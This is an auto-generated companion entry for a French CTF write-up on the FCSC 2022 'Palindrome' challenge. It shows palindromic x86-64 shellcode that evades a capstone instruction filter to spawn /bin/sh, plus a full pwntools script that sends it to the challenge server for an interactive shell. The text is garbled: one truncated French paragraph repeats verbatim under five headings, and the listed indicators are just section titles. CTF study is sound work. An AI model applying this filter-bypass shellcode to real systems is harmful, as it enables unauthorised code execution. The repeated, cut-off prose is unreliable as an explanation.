# Palindrome

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C0724165FE205505`
> Repository: nobodyisnobody/write-ups
> Original path: FCSC.2022/pwn/Palindrome/README.md
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/FCSC.2022/pwn/Palindrome/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** FCSC.2022
**Difficulty:** 

## Description

était un challenge de shellcoding du FCSC 2022. L'idée du challenge étant de faire un shellcode pouvant se lire dans les deux sens (comme un palindrome donc..) et devant néanmoins s'exécuter correctement.. Pour corser quelque peu l'exercice, les instructions de sauts diverses, ainsi que les appels d'interruption étaient filtrés par une analyse des instructions avec la librairie capstone avant l'exécution du shellcode. L'idée était plutôt sympathique, mais comme toujours, le diable se cache dans les détails... Le challenge étant mal réalisé, il était très facile de le résoudre en abusant du fait que la zone mémoire dans laquelle était exécuté le shellcode (la pile en l'occurence) était mappée

## Concept

était un challenge de shellcoding du FCSC 2022. L'idée du challenge étant de faire un shellcode pouvant se lire dans les deux sens (comme un palindrome donc..) et devant néanmoins s'exécuter correctement.. Pour corser quelque peu l'exercice, les instructions de sauts diverses, ainsi que les appels d'interruption étaient filtrés par une analyse des instructions avec la librairie capstone avant l'exécution du shellcode. L'idée était plutôt sympathique, mais comme toujours, le diable se cache dans les détails... Le challenge étant mal réalisé, il était très facile de le résoudre en abusant du fait que la zone mémoire dans laquelle était exécuté le shellcode (la pile en l'occurence) était mappée

## Objective

Reproduce the documented solution for Palindrome and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Voie de la "main droite" (ou Apollinienne)
- Voie de la "main droite" (ou Apollinienne)** (command 2)
- Voie de la "main droite" (ou Apollinienne)** (command 3)

## Tools

python, pwntools

## Phases

### analysis: **Voie de la "main droite" (ou Apollinienne)**

Nous allons donc créer une structure harmonieuse, un palindrome qui pourra donc s'exécuter dans les deux sens au cas où le sens du temps s'inverserai par exemple (on sait jamais...) Le but auquel nous devons parvenir est le même que dans le shellcode précédent: on doit mettre eax à 59 et rdi doit pointer sur une chaine '/bin/sh', et le code doit s'exécuter correctement jusqu'au syscall final, plus question de tricher en passant par dessus le code inversé... Il y a de multiples façons d'arriver à

Documented artifact:
push rax
push rbx
push rsp
pop rdi
mov al,59
mov cx,0x48b9

### analysis: **Voie de la "main droite" (ou Apollinienne)** (command 2)

Nous allons donc créer une structure harmonieuse, un palindrome qui pourra donc s'exécuter dans les deux sens au cas où le sens du temps s'inverserai par exemple (on sait jamais...) Le but auquel nous devons parvenir est le même que dans le shellcode précédent: on doit mettre eax à 59 et rdi doit pointer sur une chaine '/bin/sh', et le code doit s'exécuter correctement jusqu'au syscall final, plus question de tricher en passant par dessus le code inversé... Il y a de multiples façons d'arriver à

Documented artifact:
mov bl,val
shl rbx,8

### analysis: **Voie de la "main droite" (ou Apollinienne)** (command 3)

Nous allons donc créer une structure harmonieuse, un palindrome qui pourra donc s'exécuter dans les deux sens au cas où le sens du temps s'inverserai par exemple (on sait jamais...) Le but auquel nous devons parvenir est le même que dans le shellcode précédent: on doit mettre eax à 59 et rdi doit pointer sur une chaine '/bin/sh', et le code doit s'exécuter correctement jusqu'au syscall final, plus question de tricher en passant par dessus le code inversé... Il y a de multiples façons d'arriver à

```python
from pwn import *
import binascii

context.update(arch="amd64", os="linux")

shellc = asm('''
  mov bl,0x68
  shl rbx,8
  mov cx,0x48b9

  mov bl,0x73
  shl rbx,8
  mov cx,0x48b9

  mov bl,0x2f
  shl rbx,8
  mov cx,0x48b9

  mov bl,0x6e
  shl rbx,8
  mov cx,0x48b9

  mov bl,0x69
  shl rbx,8
  mov cx,0x48b9

  mov bl,0x62
  shl rbx,8
  mov cx,0x48b9

  mov bl,0x2f
  nop
  nop
  nop
  nop
  mov cx,0x48b9

  push rax
  push rbx
  push rsp
  pop rdi
  mov al,59
  mov cx,0x48b9
  
  mov rcx,0x5053545fb03b66b9
  mov rcx,0xb32f9090909066b9
  mov rcx,0xb36248c1e30866b9
  mov rcx,0xb36948c1e30866b9
  mov rcx,0xb36e48c1e30866b9
  mov rcx,0xb32f48c1e30866b9
  mov rcx,0xb37348c1e30866b9
  mov rcx,0xb36848c1e30866b9
''')

print('shellcode length: '+str(len(shellc)))
print(hexdump(shellc))

p = remote('challenges.france-cybersecurity-challenge.fr', '2054')
# send the shellcode encoded to hexadecimal
p.sendlineafter('):\n', binascii.hexlify(shellc)  )

p.interactive()
```

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `FCSC.2022/pwn/Palindrome/README.md`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/FCSC.2022/pwn/Palindrome/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
